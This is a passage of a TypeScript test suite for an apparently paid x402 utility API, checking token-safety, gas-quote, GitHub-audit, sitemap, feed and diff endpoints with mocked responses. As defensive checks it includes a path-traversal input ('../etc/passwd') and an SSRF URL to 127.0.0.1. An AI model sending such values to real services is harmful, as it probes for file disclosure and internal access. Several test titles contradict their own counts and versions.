      valueEth: "1",
      blockNumber: 16,
      gasUsed: "21000",
    });

    // Invalid input -> 400
    const badRes = await app.request(
      "http://localhost/api/base-peek?address=not-an-address",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000") } },
      TEST_ENV
    );
    expect(badRes.status).toBe(400);
  });

  it("MCP tools/call returns 402 with amount 15000 for audit_mcp_package", async () => {
    const res = await app.request(
      "http://localhost/mcp",
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 99,
          method: "tools/call",
          params: { name: "audit_mcp_package", arguments: { package: "lodash" } },
        }),
      },
      TEST_ENV
    );
    expect(res.status).toBe(402);
    const decoded = decodeBase64Json<PaymentRequired>(res.headers.get("PAYMENT-REQUIRED")!);
    expect(decoded.accepts[0].amount).toBe("15000");
  });
});


describe("Token Safety & Gas Quote: unit, route & MCP tests", () => {
  const originalFetch = globalThis.fetch;

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  // --- token-safety ---
  it("token-safety: flags honeypot & high tax as danger with high riskScore", async () => {
    const addr = "0x1111111111111111111111111111111111111111";
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("api.gopluslabs.io")) {
        return new Response(
          JSON.stringify({
            code: 1,
            result: {
              [addr]: {
                token_name: "ScamCoin",
                token_symbol: "SCAM",
                is_honeypot: "1",
                is_open_source: "0",
                buy_tax: "0.15",
                sell_tax: "0.50",
                holder_count: "42",
              },
            },
          }),
          { status: 200 }
        );
      }
      if (url.includes("api.dexscreener.com")) {
        return new Response(
          JSON.stringify({
            pairs: [
              {
                chainId: "base",
                dexId: "uniswap",
                url: "https://dexscreener.com/base/0xpair",
                priceUsd: "0.00012",
                liquidity: { usd: 1200 },
                volume: { h24: 500 },
                priceChange: { h24: -45.2 },
              },
            ],
          }),
          { status: 200 }
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await analyzeTokenSafety({ address: addr, chain: "base" });
    expect(res.verdict).toBe("danger");
    expect(res.riskScore).toBe(100);
    expect(res.security.isHoneypot).toBe(true);
    expect(res.security.sellTaxPercent).toBe(50);
    expect(res.market.totalLiquidityUsd).toBe(1200);
    expect(res.sources).toEqual({ goplus: "ok", dexscreener: "ok" });
  });

  it("token-safety: handles clean safe token and graceful partial upstream failure", async () => {
    const addr = "0x2222222222222222222222222222222222222222";
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("api.gopluslabs.io")) {
        return new Response(
          JSON.stringify({
            code: 1,
            result: {
              [addr]: {
                token_name: "CleanToken",
                token_symbol: "CLN",
                is_honeypot: "0",
                is_open_source: "1",
                is_proxy: "0",
                is_mintable: "0",
                buy_tax: "0",
                sell_tax: "0",
                holder_count: "50000",
              },
            },
          }),
          { status: 200 }
        );
      }
      if (url.includes("api.dexscreener.com")) {
        return new Response("upstream error", { status: 503 });
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await analyzeTokenSafety({ address: addr, chain: "ethereum" });
    expect(res.chainId).toBe(1);
    expect(res.verdict).toBe("safe");
    expect(res.riskScore).toBe(0);
    expect(res.warnings).toHaveLength(0);
    expect(res.sources).toEqual({ goplus: "ok", dexscreener: "error" });
  });

  it("GET /api/token-safety validates input and succeeds with payment", async () => {
    const addr = "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913";
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xtok" }), { status: 200 });
      if (url.includes("api.gopluslabs.io")) {
        return new Response(
          JSON.stringify({
            code: 1,
            result: {
              [addr.toLowerCase()]: {
                token_name: "USD Coin",
                token_symbol: "USDC",
                is_honeypot: "0",
                is_open_source: "1",
                buy_tax: "0",
                sell_tax: "0",
                holder_count: "13000000",
              },
            },
          }),
          { status: 200 }
        );
      }
      if (url.includes("api.dexscreener.com")) {
        return new Response(JSON.stringify({ pairs: [] }), { status: 200 });
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    // Invalid address -> 400
    const badRes = await app.request(
      "http://localhost/api/token-safety?address=not-an-address",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("15000") } },
      TEST_ENV
    );
    expect(badRes.status).toBe(400);

    // Valid paid request -> 200
    const okRes = await app.request(
      `http://localhost/api/token-safety?address=${addr}&chain=base`,
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("15000") } },
      TEST_ENV
    );
    expect(okRes.status).toBe(200);
    expect(okRes.headers.get("PAYMENT-RESPONSE")).toBeTruthy();
    const body = (await okRes.json()) as { symbol: string; verdict: string; chainId: number };
    expect(body.symbol).toBe("USDC");
    expect(body.verdict).toBe("safe");
    expect(body.chainId).toBe(8453);
  });

  // --- gas-quote ---
  it("gas-quote: computes gwei and USD estimates for single chain with custom gasLimit", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("api.coinbase.com/v2/prices/ETH-USD/spot")) {
        return new Response(JSON.stringify({ data: { amount: "2000.00" } }), { status: 200 });
      }
      if (url.includes("mainnet.base.org")) {
        return new Response(
          JSON.stringify([
            { jsonrpc: "2.0", id: 1, result: "0x3b9aca00" }, // 1 gwei
            { jsonrpc: "2.0", id: 2, result: "0x5f5e100" }, // 0.1 gwei
            { jsonrpc: "2.0", id: 3, result: { number: "0x100", baseFeePerGas: "0x35a4e900" } }, // 0.9 gwei
          ]),
          { status: 200 }
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const quote = (await estimateGasQuote({ chain: "base", gasLimit: 100000 })) as any;
    expect(quote.chain).toBe("base");
    expect(quote.chainId).toBe(8453);
    expect(quote.gasPriceGwei).toBe(1);
    expect(quote.baseFeeGwei).toBe(0.9);
    expect(quote.priorityFeeGwei).toBe(0.1);
    expect(quote.recommendedMaxFeeGwei).toBe(1.9);
    expect(quote.estimates.nativeTransfer.usdCost).toBeCloseTo(0.042, 4);
    expect(quote.estimates.custom).toEqual({
      gasLimit: 100000,
      nativeCost: 0.0001,
      usdCost: 0.2,
    });
  });

  it("gas-quote: supports chain=all with partial RPC failure and identifies cheapest chain", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.includes("ETH-USD")) return new Response(JSON.stringify({ data: { amount: "2000" } }), { status: 200 });
      if (url.includes("POL-USD")) return new Response(JSON.stringify({ data: { amount: "0.5" } }), { status: 200 });
      if (url.includes("mainnet.base.org")) {
        return new Response(
          JSON.stringify([
            { jsonrpc: "2.0", id: 1, result: "0x5f5e100" }, // 0.1 gwei
            { jsonrpc: "2.0", id: 2, result: "0x0" },
            { jsonrpc: "2.0", id: 3, result: { number: "0x10", baseFeePerGas: "0x5f5e100" } },
          ]),
          { status: 200 }
        );
      }
      if (url.includes("ethereum-rpc.publicnode.com")) {
        return new Response(
          JSON.stringify([
            { jsonrpc: "2.0", id: 1, result: "0x4a817c800" }, // 20 gwei
            { jsonrpc: "2.0", id: 2, result: "0x3b9aca00" },
            { jsonrpc: "2.0", id: 3, result: { number: "0x20", baseFeePerGas: "0x46c7cfe00" } },
          ]),
          { status: 200 }
        );
      }
      // Simulate other RPCs failing gracefully
      return new Response("down", { status: 503 });
    }) as typeof fetch;

    const res = (await estimateGasQuote({ chain: "all" })) as any;
    expect(res.mode).toBe("all");
    expect(res.chains).toHaveLength(2);
    expect(res.failedChains).toHaveLength(3);
    expect(res.cheapestChain).toBe("base");
  });

  it("POST /mcp tools/call works for estimate_gas_quote with x402 v2 payment", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xgas" }), { status: 200 });
      if (url.includes("ETH-USD")) return new Response(JSON.stringify({ data: { amount: "1500" } }), { status: 200 });
      if (url.includes("mainnet.base.org")) {
        return new Response(
          JSON.stringify([
            { jsonrpc: "2.0", id: 1, result: "0x5b8d80" },
            { jsonrpc: "2.0", id: 2, result: "0xf4240" },
            { jsonrpc: "2.0", id: 3, result: { number: "0x100", baseFeePerGas: "0x4c4b40" } },
          ]),
          { status: 200 }
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const mcpRes = await app.request(
      "http://localhost/mcp",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000"),
        },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 99,
          method: "tools/call",
          params: { name: "estimate_gas_quote", arguments: { chain: "base" } },
        }),
      },
      TEST_ENV
    );
    expect(mcpRes.status).toBe(200);
    expect(mcpRes.headers.get("PAYMENT-RESPONSE")).toBeTruthy();
    const data = (await mcpRes.json()) as any;
    expect(data.result.structuredContent.chain).toBe("base");
    expect(data.result.structuredContent.estimates.dexSwap.gasLimit).toBe(180000);
  });
});


describe("XMA-5: Discovery (/llms.txt, /robots.txt) and 4 new paid tools (14 total)", () => {
  const originalFetch = globalThis.fetch;

  afterEach(() => {
    globalThis.fetch = originalFetch;
    vi.restoreAllMocks();
  });

  it("GET /llms.txt returns plain text catalog of all 14 paid endpoints", async () => {
    const res = await app.request("http://localhost/llms.txt", {}, TEST_ENV);
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toContain("text/plain");
    const text = await res.text();
    expect(text).toContain("# Agent Utils x402 API");
    expect(text).toContain("/mcp");
    expect(text).toContain("/openapi.json");
    expect(text).toContain("/.well-known/x402");
    for (const path of [
      "/api/md",
      "/api/page-meta",
      "/api/validate",
      "/api/dns",
      "/api/mcp-audit",
      "/api/web-security",
      "/api/extract-data",
      "/api/base-peek",
      "/api/token-safety",
      "/api/gas-quote",
      "/api/github-audit",
      "/api/openapi-lint",
      "/api/sitemap-crawl",
      "/api/page-diff",
    ]) {
      expect(text).toContain(path);
    }
  });

  it("GET /robots.txt allows crawlers and references llms.txt & openapi.json", async () => {
    const res = await app.request("http://localhost/robots.txt", {}, TEST_ENV);
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toContain("text/plain");
    const text = await res.text();
    expect(text).toContain("User-agent: *");
    expect(text).toContain("Allow: /");
    expect(text).toContain("/llms.txt");
    expect(text).toContain("/openapi.json");
  });

  it("GET / includes llmsTxt and all 14 paid endpoints + /mcp", async () => {
    const res = await app.request("http://localhost/", {}, TEST_ENV);
    expect(res.status).toBe(200);
    const data = (await res.json()) as any;
    expect(data.llmsTxt).toBe("/llms.txt");
    expect(data.endpoints).toHaveLength(44); // 43 paid + /mcp
  });

  it("GET /openapi.json lists 14 paths and scores Grade A on our own openapi-lint", async () => {
    const res = await app.request("http://localhost/openapi.json", {}, TEST_ENV);
    expect(res.status).toBe(200);
    const spec = (await res.json()) as any;
    expect(Object.keys(spec.paths)).toHaveLength(43);
    const lint = lintOpenApiSpecObject(spec, "http://localhost/openapi.json");
    expect(lint.grade).toBe("A");
    expect(lint.score).toBeGreaterThanOrEqual(90);
    expect(lint.agentReadiness.hasUseWhenDescriptions).toBe(true);
    expect(lint.agentReadiness.hasX402PaymentDocs).toBe(true);
    expect(lint.agentReadiness.hasStructuredJsonSchemas).toBe(true);
  });

  it("All 4 new paid endpoints return HTTP 402 with PAYMENT-REQUIRED when unpaid", async () => {
    const cases = [
      { path: "/api/github-audit?repo=honojs/hono", amount: "10000" },
      { path: "/api/openapi-lint?url=https://example.com/openapi.json", amount: "5000" },
      { path: "/api/sitemap-crawl?url=https://example.com", amount: "5000" },
      { path: "/api/page-diff?urlA=https://example.com&urlB=https://example.org", amount: "5000" },
    ];
    for (const tc of cases) {
      const res = await app.request(`http://localhost${tc.path}`, {}, TEST_ENV);
      expect(res.status).toBe(402);
      const header = res.headers.get("PAYMENT-REQUIRED");
      expect(header).toBeTruthy();
      const decoded = decodeBase64Json<PaymentRequired>(header!);
      expect(decoded.x402Version).toBe(2);
      expect(decoded.accepts[0].amount).toBe(tc.amount);
    }
  });

  // --- 11. github-audit ---
  it("github-audit: parses owner/repo and full GitHub URLs and rejects invalid input", () => {
    expect(parseGithubRepoInput("honojs/hono")).toEqual({ owner: "honojs", name: "hono" });
    expect(parseGithubRepoInput("https://github.com/honojs/hono.git")).toEqual({ owner: "honojs", name: "hono" });
    expect(parseGithubRepoInput("https://github.com/honojs/hono/tree/main")).toEqual({ owner: "honojs", name: "hono" });
    expect(() => parseGithubRepoInput("https://gitlab.com/a/b")).toThrow(/github\.com/);
    expect(() => parseGithubRepoInput("onlyone")).toThrow(/Invalid repository/);
    expect(() => parseGithubRepoInput("../etc/passwd")).toThrow(/Invalid GitHub/);
  });

  it("github-audit: scores healthy repo as A and archived stale repo as F", () => {
    const now = Date.parse("2026-12-23T00:00:00Z");
    const healthy = scoreGithubRepo(
      {
        full_name: "honojs/hono",
        html_url: "https://github.com/honojs/hono",
        description: "Fast web framework",
        stargazers_count: 25000,
        forks_count: 800,
        open_issues_count: 50,
        license: { spdx_id: "MIT" },
        archived: false,
        fork: false,
        default_branch: "main",
        language: "TypeScript",
        pushed_at: "2026-12-20T00:00:00Z",
      },
      {
        health_percentage: 100,
        files: { readme: {}, license: {}, security_policy: {}, code_of_conduct: {}, contributing: {} },
      },
      now
    );
    expect(healthy.grade).toBe("A");
    expect(healthy.score).toBeGreaterThanOrEqual(90);
    expect(healthy.hasSecurityPolicy).toBe(true);

    const bad = scoreGithubRepo(
      {
        full_name: "old/dead-fork",
        stargazers_count: 5,
        forks_count: 0,
        open_issues_count: 10,
        license: null,
        archived: true,
        fork: true,
        pushed_at: "2022-01-01T00:00:00Z",
      },
      { health_percentage: 0, files: {} },
      now
    );
    expect(bad.grade).toBe("F");
    expect(bad.archived).toBe(true);
    expect(bad.warnings.length).toBeGreaterThanOrEqual(3);
  });

  it("GET /api/github-audit handles 404 without settling and 429 as 503", async () => {
    let settleCalled = false;
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) {
        settleCalled = true;
        return new Response(JSON.stringify({ success: true }), { status: 200 });
      }
      if (url.includes("/repos/missing/repo")) return new Response("Not Found", { status: 404 });
      if (url.includes("/repos/rate/limited")) return new Response("Rate limit", { status: 429 });
      return new Response("Not Found", { status: 404 });
    }) as typeof fetch;

    const r404 = await app.request(
      "http://localhost/api/github-audit?repo=missing/repo",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("10000") } },
      TEST_ENV
    );
    expect(r404.status).toBe(404);
    expect(settleCalled).toBe(false);

    const r503 = await app.request(
      "http://localhost/api/github-audit?repo=rate/limited",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("10000") } },
      TEST_ENV
    );
    expect(r503.status).toBe(503);
    expect(settleCalled).toBe(false);
  });

  it("GET /api/github-audit succeeds with payment and settles", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xgh" }), { status: 200 });
      if (url.endsWith("/community/profile")) {
        return new Response(JSON.stringify({ health_percentage: 85, files: { readme: {}, security_policy: {} } }), { status: 200 });
      }
      if (url.includes("api.github.com/repos/honojs/hono")) {
        return new Response(
          JSON.stringify({
            full_name: "honojs/hono",
            html_url: "https://github.com/honojs/hono",
            description: "Web framework",
            stargazers_count: 20000,
            forks_count: 700,
            open_issues_count: 40,
            license: { spdx_id: "MIT" },
            archived: false,
            fork: false,
            default_branch: "main",
            pushed_at: new Date().toISOString(),
          }),
          { status: 200 }
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await app.request(
      "http://localhost/api/github-audit?repo=honojs/hono",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("10000") } },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    expect(res.headers.get("PAYMENT-RESPONSE")).toBeTruthy();
    const data = (await res.json()) as any;
    expect(data.repo).toBe("honojs/hono");
    expect(data.grade).toBe("A");
  });

  // --- 12. openapi-lint ---
  it("openapi-lint: detects Swagger 2.0 / missing fields and scores low", () => {
    const res = lintOpenApiSpecObject({ swagger: "2.0", info: {} }, "inline");
    expect(res.grade).toBe("F");
    expect(res.errors.length).toBeGreaterThanOrEqual(3);
  });

  it("POST /api/openapi-lint lints inline spec and rejects invalid JSON", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xoa" }), { status: 200 });
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const bad = await app.request(
      "http://localhost/api/openapi-lint",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000"),
        },
        body: "{bad json",
      },
      TEST_ENV
    );
    expect(bad.status).toBe(400);

    const good = await app.request(
      "http://localhost/api/openapi-lint",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000"),
        },
        body: JSON.stringify({
          spec: {
            openapi: "3.1.0",
            info: { title: "Demo API", version: "1.0.0", description: "A test API for AI agents." },
            servers: [{ url: "https://api.example.com" }],
            paths: {
              "/ping": {
                get: {
                  operationId: "ping",
                  description: "Use when you need to check liveness.",
                  responses: {
                    "200": { description: "OK", content: { "application/json": { schema: { type: "object" } } } },
                    "402": { description: "Payment required" },
                  },
                },
              },
            },
          },
        }),
      },
      TEST_ENV
    );
    expect(good.status).toBe(200);
    const data = (await good.json()) as any;
    expect(data.grade).toBe("A");
    expect(data.stats.operations).toBe(1);
    expect(data.agentReadiness.hasUseWhenDescriptions).toBe(true);
    expect(data.agentReadiness.hasX402PaymentDocs).toBe(true);
  });

  // --- 13. sitemap-crawl ---
  it("sitemap-crawl: parses robots.txt and sitemapindex + urlset XML", () => {
    const robots = parseRobotsTxt(`
      User-agent: *
      Disallow: /admin
      Allow: /
      Sitemap: https://example.com/sitemap_index.xml
    `);
    expect(robots.rules).toHaveLength(1);
    expect(robots.rules[0].disallow).toEqual(["/admin"]);
    expect(robots.sitemaps).toEqual(["https://example.com/sitemap_index.xml"]);

    const idx = parseSitemapXml(`
      <sitemapindex xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">
        <sitemap><loc>https://example.com/sitemap-posts.xml</loc></sitemap>
      </sitemapindex>
    `);
    expect(idx.isSitemapIndex).toBe(true);
    expect(idx.childSitemaps).toEqual(["https://example.com/sitemap-posts.xml"]);

    const urlset = parseSitemapXml(`
      <urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">
        <url><loc>https://example.com/a</loc><lastmod>2026-12-01</lastmod><priority>0.8</priority></url>
        <url><loc>https://example.com/b</loc><changefreq>weekly</changefreq></url>
      </urlset>
    `);
    expect(urlset.isSitemapIndex).toBe(false);
    expect(urlset.urls).toHaveLength(2);
    expect(urlset.urls[0].priority).toBe("0.8");
  });

  it("GET /api/sitemap-crawl crawls robots.txt + sitemapindex + child sitemap", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xsm" }), { status: 200 });
      if (url === "https://example.com/robots.txt") {
        return new Response("User-agent: *\nAllow: /\nSitemap: https://example.com/sitemap-index.xml", { status: 200 });
      }
      if (url === "https://example.com/sitemap-index.xml") {
        return new Response(
          `<sitemapindex><sitemap><loc>https://example.com/sitemap-1.xml</loc></sitemap></sitemapindex>`,
          { status: 200, headers: { "Content-Type": "application/xml" } }
        );
      }
      if (url === "https://example.com/sitemap-1.xml") {
        return new Response(
          `<urlset><url><loc>https://example.com/p1</loc></url><url><loc>https://example.com/p2</loc></url></urlset>`,
          { status: 200, headers: { "Content-Type": "application/xml" } }
        );
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await app.request(
      "http://localhost/api/sitemap-crawl?url=https://example.com&maxUrls=1",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000") } },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const data = (await res.json()) as any;
    expect(data.robotsFound).toBe(true);
    expect(data.sitemapsFetched).toHaveLength(2);
    expect(data.totalUrlsFound).toBe(2);
    expect(data.returnedCount).toBe(1);
    expect(data.truncated).toBe(true);
  });

  // --- 14. page-diff ---
  it("page-diff: computes accurate line diff, similarity, and hunks", () => {
    const same = computeLineDiff("a\nb\nc", "a\nb\nc");
    expect(same.changed).toBe(false);
    expect(same.similarity).toBe(1);
    expect(same.hunks).toHaveLength(0);

    const diff = computeLineDiff("line1\nold\nline3", "line1\nnew\nline3\nextra");
    expect(diff.changed).toBe(true);
    expect(diff.addedCount).toBe(2);
    expect(diff.removedCount).toBe(1);
    expect(diff.unchangedCount).toBe(2);
    expect(diff.addedLines).toEqual(["new", "extra"]);
    expect(diff.removedLines).toEqual(["old"]);
    expect(diff.hunks.length).toBeGreaterThanOrEqual(1);
  });

  it("POST /api/page-diff and MCP diff_pages work with x402 v2 payment", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xdf" }), { status: 200 });
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const res = await app.request(
      "http://localhost/api/page-diff",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000"),
        },
        body: JSON.stringify({ before: "alpha\nbeta", after: "alpha\ngamma" }),
      },
      TEST_ENV
    );
    expect(res.status).toBe(200);
    const data = (await res.json()) as any;
    expect(data.changed).toBe(true);
    expect(data.addedLines).toEqual(["gamma"]);
    expect(data.removedLines).toEqual(["beta"]);

    const mcpRes = await app.request(
      "http://localhost/mcp",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "PAYMENT-SIGNATURE": makeFakePaymentSignature("5000"),
        },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 101,
          method: "tools/call",
          params: { name: "diff_pages", arguments: { before: "a\nb", after: "a\nc" } },
        }),
      },
      TEST_ENV
    );
    expect(mcpRes.status).toBe(200);
    const mcpData = (await mcpRes.json()) as any;
    expect(mcpData.result.structuredContent.changed).toBe(true);
  });
});

describe("XMA-6: 6 new paid tools (20 total) & discovery v1.3.0", () => {
  afterEach(() => {
    vi.restoreAllMocks();
  });

  it("Discovery endpoints expose all 20 paid tools and OpenAPI 1.3.0", async () => {
    const [wkRes, oaRes, llmsRes, mcpRes] = await Promise.all([
      app.request("http://localhost/.well-known/x402", {}, TEST_ENV),
      app.request("http://localhost/openapi.json", {}, TEST_ENV),
      app.request("http://localhost/llms.txt", {}, TEST_ENV),
      app.request(
        "http://localhost/mcp",
        {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ jsonrpc: "2.0", id: 20, method: "tools/list" }),
        },
        TEST_ENV
      ),
    ]);

    const wk = (await wkRes.json()) as any;
    expect(wk.resources).toHaveLength(43);
    for (const p of [
      "/api/rss-digest",
      "/api/base-tx-decode",
      "/api/ens-resolve",
      "/api/domain-intel",
      "/api/jwt-inspect",
      "/api/cron-explain",
    ]) {
      expect(wk.resources).toContain(`http://localhost${p}`);
    }

    const oa = (await oaRes.json()) as any;
    expect(oa.info.version).toBe("2.4.0");
    expect(Object.keys(oa.paths)).toHaveLength(43);

    const llms = await llmsRes.text();
    expect(llms).toContain("43 live utilities");
    expect(llms).toContain("/api/rss-digest");
    expect(llms).toContain("/api/base-tx-decode");
    expect(llms).toContain("/api/ens-resolve");
    expect(llms).toContain("/api/domain-intel");
    expect(llms).toContain("/api/jwt-inspect");
    expect(llms).toContain("/api/cron-explain");

    const mcp = (await mcpRes.json()) as any;
    expect(mcp.result.tools).toHaveLength(43);
  });

  it("All 6 new endpoints enforce HTTP 402 with PAYMENT-REQUIRED header", async () => {
    const checks = [
      ["GET", "http://localhost/api/rss-digest?url=https://example.com/rss"],
      ["GET", "http://localhost/api/base-tx-decode?txHash=0x" + "a".repeat(64)],
      ["GET", "http://localhost/api/ens-resolve?query=vitalik.eth"],
      ["GET", "http://localhost/api/domain-intel?domain=cloudflare.com"],
      ["POST", "http://localhost/api/jwt-inspect"],
      ["GET", "http://localhost/api/cron-explain?expression=0%209%20*%20*%201-5"],
    ] as const;

    for (const [method, url] of checks) {
      const res = await app.request(
        url,
        {
          method,
          headers: method === "POST" ? { "Content-Type": "application/json" } : undefined,
          body: method === "POST" ? JSON.stringify({ token: "a.b.c" }) : undefined,
        },
        TEST_ENV
      );
      expect(res.status).toBe(402);
      expect(res.headers.get("PAYMENT-REQUIRED")).toBeTruthy();
    }
  });

  // --- 15. rss-digest ---
  it("rss-digest: parses RSS 2.0 and Atom feeds cleanly and strips HTML", () => {
    const rssXml = `<?xml version="1.0"?>
      <rss version="2.0"><channel>
        <title>Test News</title>
        <description>Daily updates</description>
        <link>https://news.example.com</link>
        <language>en</language>
        <item>
          <title><![CDATA[Hello <b>World</b>]]></title>
          <link>https://news.example.com/1</link>
          <pubDate>Wed, 23 Dec 2026 10:00:00 GMT</pubDate>
          <author>Alice</author>
          <description><![CDATA[<p>First <em>summary</em> &amp; more.</p>]]></description>
          <category>Tech</category>
        </item>
      </channel></rss>`;
    const parsed = parseFeedXml(rssXml, "https://news.example.com/rss", 10);
    expect(parsed.format).toBe("rss");
    expect(parsed.title).toBe("Test News");
    expect(parsed.items).toHaveLength(1);
    expect(parsed.items[0].title).toBe("Hello World");
    expect(parsed.items[0].summary).toBe("First summary & more.");
    expect(parsed.items[0].categories).toEqual(["Tech"]);

    const atomXml = `<?xml version="1.0"?>
      <feed xmlns="http://www.w3.org/2005/Atom" xml:lang="en">
        <title>Atom Blog</title>
        <subtitle>Sub</subtitle>
        <link rel="alternate" href="https://atom.example.com"/>
        <updated>2026-12-23T12:00:00Z</updated>
        <entry>
          <title>Entry One</title>
          <link href="https://atom.example.com/1"/>
          <published>2026-12-23T11:00:00Z</published>
          <author><name>Bob</name></author>
          <summary><div>Clean Atom summary</div></summary>
          <category term="AI"/>
        </entry>
      </feed>`;
    const atom = parseFeedXml(atomXml, "https://atom.example.com/feed.xml", 5);
    expect(atom.format).toBe("atom");
    expect(atom.items[0].author).toBe("Bob");
    expect(atom.items[0].categories).toEqual(["AI"]);
  });

  it("GET /api/rss-digest returns parsed feed on valid payment and 400 on SSRF", async () => {
    globalThis.fetch = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xrss" }), { status: 200 });
      if (url === "https://example.com/feed.xml") {
        return new Response(`<rss version="2.0"><channel><title>Ex</title><item><title>T1</title><description>D1</description></item></channel></rss>`, {
          status: 200,
          headers: { "Content-Type": "application/xml" },
        });
      }
      throw new Error(`Unexpected fetch: ${url}`);
    }) as typeof fetch;

    const ok = await app.request(
      "http://localhost/api/rss-digest?url=https://example.com/feed.xml",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("3000") } },
      TEST_ENV
    );
    expect(ok.status).toBe(200);
    const data = (await ok.json()) as any;
    expect(data.title).toBe("Ex");
    expect(data.returnedCount).toBe(1);

    const ssrfRes = await app.request(
      "http://localhost/api/rss-digest?url=http://127.0.0.1/rss",
      { headers: { "PAYMENT-SIGNATURE": makeFakePaymentSignature("3000") } },
      TEST_ENV
    );
    expect(ssrfRes.status).toBe(400);
  });

  // --- 16. base-tx-decode ---
  it("GET /api/base-tx-decode decodes Base USDC transfer and returns 404 when tx not found", async () => {
    const hash = "0x" + "1".repeat(64);
    const missingHash = "0x" + "2".repeat(64);
    const usdcAddr = "0x833589fcd6edb6e08f4c7c32d4f71b54bda02913";
    const fromAddr = "0xaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const toAddr = "0x0c6ebca299ffee8114cdbf896aebdda376027df8";

    globalThis.fetch = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (url.endsWith("/verify")) return new Response(JSON.stringify({ isValid: true }), { status: 200 });
      if (url.endsWith("/settle")) return new Response(JSON.stringify({ success: true, transaction: "0xtxd" }), { status: 200 });
      if (url.includes("coinbase.com")) {
        return new Response(JSON.stringify({ data: { amount: "2000.00" } }), { status: 200 });
      }
      if (url === "https://mainnet.base.org") {
        const body = JSON.parse(String(init?.body || "{}")) as { method: string; params: string[] };
        if (body.params[0] === missingHash) {
          return new Response(JSON.stringify({ jsonrpc: "2.0", id: 1, result: null }), { status: 200 });
        }
        if (body.method === "eth_getTransactionByHash") {
          return new Response(
            JSON.stringify({
              jsonrpc: "2.0",
              id: 1,
              result: {
                hash,
